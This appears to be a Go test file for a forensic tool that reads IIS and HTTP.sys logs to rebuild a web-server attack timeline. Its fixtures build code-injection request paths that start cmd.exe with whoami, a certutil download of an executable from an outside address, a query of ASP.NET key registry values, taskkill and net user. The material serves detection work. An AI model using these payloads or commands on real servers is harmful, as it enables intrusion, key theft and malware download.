package trace

import (
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/get-sybers/slopmop/internal/evidence"
	"github.com/get-sybers/slopmop/internal/indicator"
	"github.com/get-sybers/slopmop/internal/injection"
	"github.com/get-sybers/slopmop/internal/weblog"
)

// The parts of a path that injects code, as an IIS log holds it: a space
// written as "+", a curly quotation mark and a line separator. No path
// here works as a request.
const (
	lineSep = "\u2028"
	carrier = "/.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.1.2_none_0a1b/default.aspx"
	other   = "/.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9.9_none_ffff/default.aspx"
)

// injecting is the path of a request that starts a program with arguments.
func injecting(program, arguments, page string) string {
	code := []string{"Shared Sub New()", "Process.Start(\u201c" + program + "\u201d,\u201c" + arguments + "\u201d)", "End Sub", "Sub R(__ctrl)"}
	return "/:\u201d,1)" + lineSep + strings.Join(code, lineSep) + page
}

// iis is a line of a W3C log of 9 December 2026.
func iis(clock, client, stem string, status int) string {
	return fmt.Sprintf("2026-12-09 %s 192.0.2.20 GET %s - 443 - %s - - %d 0 0 9\n", clock, strings.ReplaceAll(stem, " ", "+"), client, status)
}

const iisHead = "#Software: Microsoft Internet Information Services 10.0\n" +
	"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken\n"

func injected(t *testing.T, files []evidence.File, texts map[string]string) map[string]Step {
	t.Helper()
	tables := loadTables(t)
	var err error
	if tables.Injections, err = injection.Load(); err != nil {
		t.Fatal(err)
	}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, tables).Steps {
		steps[s.File.Path] = s
	}
	return steps
}

// The code a request injects is read on its line: the commands it starts are
// those of the log, dated by the request, and each code stands once, with
// the requests that carry it, the files that hold it and those it writes.
func TestBuildReadsInjectedCode(t *testing.T) {
	const (
		log      = "inetpub/logs/LogFiles/W3SVC1/u_ex261209.log"
		record   = "Temporary ASP.NET Files/root/5b1f9a2c/d07e3b61/default.aspx.cdcab7d2.compiled"
		assembly = "Temporary ASP.NET Files/root/5b1f9a2c/d07e3b61/App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll"
		put      = "Windows/Temp/o_k3x9qa.txt"
		page     = "inetpub/wwwroot/default.aspx"
	)
	whoami := injecting("cmd.exe", `/c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1`, carrier)
	elsewhere := injecting("cmd.exe", `/c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1`, other)
	fetch := injecting("cmd.exe", "/c certutil -urlcache -f http://198.51.100.200/a.exe a.exe", carrier)
	held := strings.NewReplacer("&", "&amp;", ">", "&gt;").Replace(whoami)
	texts := map[string]string{
		log: iisHead +
			iis("14:00:00", "192.0.2.14", "/default.aspx", 200) +
			iis("14:21:06", "203.0.113.77", elsewhere, 404) +
			iis("14:21:07", "203.0.113.77", whoami, 500) +
			iis("14:21:09", "203.0.113.77", "/o_k3x9qa.txt", 200) +
			iis("14:25:02", "203.0.113.9", fetch, 500),
		record: `<?xml version="1.0" encoding="utf-8"?>` + "\n" + `<preserve resultType="3" virtualPath="` + held + `" assembly="App_Web_default.aspx.cdcab7d2.kq3xw0ah" />`,
		put:    "iis apppool\\defaultapppool\n",
		page:   "<%@ Page Language=\"C#\" %>\n",
	}
	made := time.Date(2026, 12, 9, 14, 21, 8, 0, time.UTC)
	steps := injected(t, []evidence.File{
		{Path: log, Role: evidence.Output},
		{Path: record, Role: evidence.Other, Modified: made},
		{Path: assembly, Role: evidence.Other, Note: evidence.Binary, Modified: made, Strings: []string{"~" + whoami}},
		{Path: put, Role: evidence.Output, Modified: made},
		{Path: page, Role: evidence.Other},
	}, texts)

	s := steps[log]
	if len(s.Injections) != 2 || s.Dropped != 0 {
		t.Fatalf("the log has %d injections and %d dropped, want 2 and 0: %+v", len(s.Injections), s.Dropped, s.Injections)
	}
	first, second := s.Injections[0], s.Injections[1]
	at := func(clock string) time.Time {
		parsed, err := time.Parse(time.RFC3339, "2026-12-09T"+clock+"Z")
		if err != nil {
			t.Fatal(err)
		}
		return parsed
	}
	for _, tt := range []struct {
		name      string
		got, want any
	}{
		{"form", first.Form, "NemesIIS"},
		{"code", first.Code, `Process.Start("cmd.exe","/c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1")`},
		{"commands", first.Commands, []string{`cmd.exe /c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1`}},
		{"tools", first.Tools, []string{"cmd.exe", "whoami"}},
		{"requests", first.Requests.Count, 2},
		{"first request", first.Requests.First, at("14:21:06")},
		{"last request", first.Requests.Last, at("14:21:07")},
		{"lines of the requests", []int{first.Requests.Kept[0].Line, first.Requests.Kept[1].Line}, []int{4, 5}},
		{"clients", first.Clients, []string{"203.0.113.77"}},
		{"statuses", first.Statuses, []int{404, 500}},
		{"pages", len(first.Pages), 2},
		{"held", first.Held, []string{assembly, record}},
		{"wrote", first.Wrote, []string{put}},
		{"commands of the second", second.Commands, []string{"cmd.exe /c certutil -urlcache -f http://198.51.100.200/a.exe a.exe"}},
		{"clients of the second", second.Clients, []string{"203.0.113.9"}},
		{"held of the second", len(second.Held) + len(second.Wrote), 0},
		{"tools of the log", s.Tools, []string{"cmd.exe", "whoami", "certutil"}},
		{"outputs of the log", s.Outputs, []string{put}},
		{"asks of the log", s.Asks, []string{assembly, record, put}},
		{"activities of the log", activities(s), []string{"FileDownload", "CodeInjectionRequest"}},
	} {
		if fmt.Sprint(tt.got) != fmt.Sprint(tt.want) {
			t.Errorf("%s = %v, want %v", tt.name, tt.got, tt.want)
		}
	}
	// A command stands on the line of the request that carries it, and is dated by it.
	if c := s.Commands[1]; c.Tool != "whoami" || c.Line != 4 || !strings.HasPrefix(c.Text, "whoami > ") {
		t.Errorf("the command of whoami = %+v, want it on line 4", c)
	}
	if span, ok := s.Running("whoami"); !ok || !span.First.Equal(at("14:21:06")) || !span.Last.Equal(at("14:21:07")) {
		t.Errorf("Running(whoami) = %v, %v", span, ok)
	}
	if span, ok := s.During("Discovery"); !ok || !span.First.Equal(at("14:21:06")) {
		t.Errorf("During(Discovery) = %v, %v", span, ok)
	}
	for _, hit := range s.Activities {
		if hit.Name != "CodeInjectionRequest" {
			continue
		}
		want := `2026-12-09T14:21:06Z 203.0.113.77 GET 404 /:",1); Shared Sub New(); Process.Start("cmd.exe","/c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1"); End Sub; Sub R(__ctrl)/.../`
		if hit.Lines != 3 || !strings.HasPrefix(hit.Evidence[0].Text, want) {
			t.Errorf("CodeInjectionRequest shows %d lines, the first %q", hit.Lines, hit.Evidence[0].Text)
		}
	}
	// A file that holds the code shows what the code starts, and the requests that carry it use the file.
	for _, path := range []string{record, assembly} {
		h := steps[path]
		if len(h.Holds) != 1 || h.Holds[0].Code != first.Code || !slices.Equal(h.Holds[0].Tools, []string{"cmd.exe", "whoami"}) {
			t.Errorf("%s holds %+v, want the code of the first injection", path, h.Holds)
		}
		if !slices.Equal(h.Tools, []string{"cmd.exe", "whoami"}) || !slices.Contains(h.Tactics, "Discovery") {
			t.Errorf("%s: tools %q and tactics %q", path, h.Tools, h.Tactics)
		}
		if h.Requests.Count != 2 || h.Requests.Kept[0].Line != 4 || h.Requests.Kept[1].Line != 5 {
			t.Errorf("%s is used by %+v, want the two requests that carry its code", path, h.Requests)
		}
	}
	// The file a command wrote is used by the requests that wrote it and by the one that read it back.
	if got := steps[put].Requests; got.Count != 3 || got.Kept[2].Line != 6 || got.Kept[2].Text != "2026-12-09T14:21:09Z 203.0.113.77 GET 200 /o_k3x9qa.txt" {
		t.Errorf("the output is used by %+v, want three requests, the last the one that read it back", got)
	}
	if got := steps[page].Requests.Count; got != 0 {
		t.Errorf("the page of a visitor is used by %d requests, want none", got)
	}
}

func activities(s Step) []string {
	names := make([]string, len(s.Activities))
	for i, hit := range s.Activities {
		names[i] = hit.Name
	}
	return names
}

// A log keeps so many different codes and counts the requests past them, and
// a text with a line break that injects nothing is read as it stands.
func TestBuildBoundsInjectedCode(t *testing.T) {
	var log strings.Builder
	log.WriteString(iisHead)
	for i := range MaxInjections + 3 {
		log.WriteString(iis("14:00:00", "203.0.113.77", injecting("cmd.exe", fmt.Sprintf("/c echo %d", i), carrier), 500))
	}
	note := "a line separator" + lineSep + "in a note\nShared Sub New() of a class\n"
	// A file that quotes a request as the log writes it holds the code with "+" for each space.
	quote := "found: " + strings.ReplaceAll(injecting("cmd.exe", "/c net user", carrier), " ", "+") + "\n"
	steps := injected(t, []evidence.File{
		{Path: "u_ex.log", Role: evidence.Output}, {Path: "note.txt", Role: evidence.Output}, {Path: "grep.txt", Role: evidence.Output},
	}, map[string]string{"u_ex.log": log.String(), "note.txt": note, "grep.txt": quote})
	if s := steps["grep.txt"]; len(s.Holds) != 1 || !slices.Equal(s.Holds[0].Commands, []string{"cmd.exe /c net user"}) || !slices.Contains(s.Tools, "net") {
		t.Errorf("a file that quotes a logged request holds %+v and runs %q", s.Holds, s.Tools)
	}
	if s := steps["u_ex.log"]; len(s.Injections) != MaxInjections || s.Dropped != 3 {
		t.Errorf("a log of %d codes keeps %d and drops %d, want %d and 3", MaxInjections+3, len(s.Injections), s.Dropped, MaxInjections)
	}
	if s := steps["note.txt"]; len(s.Holds) != 0 || len(s.Tools) != 0 {
		t.Errorf("a note holds %+v and runs %q, want nothing", s.Holds, s.Tools)
	}
}

// httpErr is a line of the error log of HTTP.sys of 9 December 2026, as a
// server that names its fields writes it.
func httpErr(clock, client, target, status, reason string) string {
	return fmt.Sprintf("2026-12-09 %s %s 50000 192.0.2.20 443 HTTP/1.1 GET %s - %s - %s -\n", clock, client, target, status, reason)
}

const httpErrHead = "#Software: Microsoft HTTP API 2.0\n" +
	"#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid s-reason s-queuename\n"

// sentRaw is a path as a client sends it, which the error log copies where
// HTTP.sys does not parse it.
func sentRaw(path string) string {
	return strings.NewReplacer(" ", "%20", lineSep, "%E2%80%A8", "\u201c", "%E2%80%9C", "\u201d", "%E2%80%9D").Replace(path)
}

// A request HTTP.sys answered itself is an attempt: its code is listed and
// counted as refused, it starts nothing, shows no command and uses no file.
// A request a worker process abandoned is read as one the server read.
func TestBuildReadsRefusedRequests(t *testing.T) {
	const (
		log    = "HTTPERR/httperr1.log"
		record = "Temporary ASP.NET Files/root/5b1f9a2c/d07e3b61/default.aspx.cdcab7d2.compiled"
	)
	whoami := injecting("cmd.exe", "/c whoami", carrier)
	keys := injecting("cmd.exe", `/c reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys`, carrier)
	stop := injecting("cmd.exe", "/c taskkill /f /im w3wp.exe", carrier)
	tables := loadTables(t)
	var err error
	if tables.Injections, err = injection.Load(); err != nil {
		t.Fatal(err)
	}
	if tables.Reasons, err = weblog.LoadReasons(); err != nil {
		t.Fatal(err)
	}
	texts := map[string]string{
		log: httpErrHead +
			httpErr("14:20:58", "203.0.113.77", sentRaw(whoami), "400", "URL") +
			httpErr("14:21:02", "203.0.113.77", sentRaw(whoami), "400", "URL") +
			httpErr("14:22:00", "203.0.113.78", sentRaw(keys), "400", "BadRequest") +
			httpErr("14:41:05", "203.0.113.9", strings.ReplaceAll(stop, " ", "+"), "-", "Connection_Abandoned_By_AppPool"),
		record: `<preserve virtualPath="` + whoami + `" assembly="App_Web_kq3xw0ah" />`,
	}
	steps := map[string]Step{}
	for _, s := range Build([]evidence.File{{Path: log, Role: evidence.Output}, {Path: record, Role: evidence.Other}}, texts, tables).Steps {
		steps[s.File.Path] = s
	}
	s := steps[log]
	if s.Log != weblog.FormatHTTPError || len(s.Injections) != 3 {
		t.Fatalf("the log is read as %q with %d injections, want httperr with 3: %+v", s.Log, len(s.Injections), s.Injections)
	}
	for _, tt := range []struct {
		name      string
		got, want any
	}{
		{"requests of the first", s.Injections[0].Requests.Count, 2},
		{"refused of the first", s.Injections[0].Refused, 2},
		{"reasons of the first", s.Injections[0].Reasons, []string{"URL"}},
		{"commands of the first", s.Injections[0].Commands, []string{"cmd.exe /c whoami"}},
		{"held of the first", s.Injections[0].Held, []string{record}},
		{"reasons of the second", s.Injections[1].Reasons, []string{"BadRequest"}},
		{"refused of the third", s.Injections[2].Refused, 0},
		{"tools of the log", s.Tools, []string{"cmd.exe", "taskkill"}},
		{"activities of the log", activities(s), []string{"CodeInjectionRequest", "RefusedInjectionRequest"}},
		{"asks of the log", len(s.Asks), 0},
		{"requests that use the file", steps[record].Requests.Count, 0},
	} {
		if fmt.Sprint(tt.got) != fmt.Sprint(tt.want) {
			t.Errorf("%s = %v, want %v", tt.name, tt.got, tt.want)
		}
	}
	for _, hit := range s.Activities {
		first := hit.Evidence[0]
		switch hit.Name {
		case "RefusedInjectionRequest":
			want := "2026-12-09T14:20:58Z 203.0.113.77 GET 400:URL /:\u201d,1)%E2%80%A8Shared Sub New()"
			if hit.Lines != 3 || !strings.HasPrefix(first.Text, want) || first.By[0].Value != "203.0.113.77" {
				t.Errorf("RefusedInjectionRequest shows %d lines, the first %q by %v", hit.Lines, first.Text, first.By)
			}
		case "CodeInjectionRequest":
			want := `2026-12-09T14:41:05Z 203.0.113.9 GET -:Connection_Abandoned_By_AppPool /:",1); Shared Sub New(); Process.Start("cmd.exe","/c taskkill /f /im w3wp.exe")`
			if hit.Lines != 1 || !strings.HasPrefix(first.Text, want) {
				t.Errorf("CodeInjectionRequest shows %d lines, the first %q", hit.Lines, first.Text)
			}
		}
	}
	// The client of a refused attempt is an indicator of the log, as that of any request that shows something.
	for _, client := range []string{"203.0.113.77", "203.0.113.78", "203.0.113.9"} {
		if !slices.ContainsFunc(s.Matches, func(m indicator.Match) bool { return m.Value == client }) {
			t.Errorf("the client %s is no indicator of the log", client)
		}
	}
	if span, ok := s.During("Discovery"); ok && span.First.Before(time.Date(2026, 12, 9, 14, 41, 5, 0, time.UTC)) {
		t.Errorf("Discovery is dated %v, by a request HTTP.sys refused", span.First)
	}
}
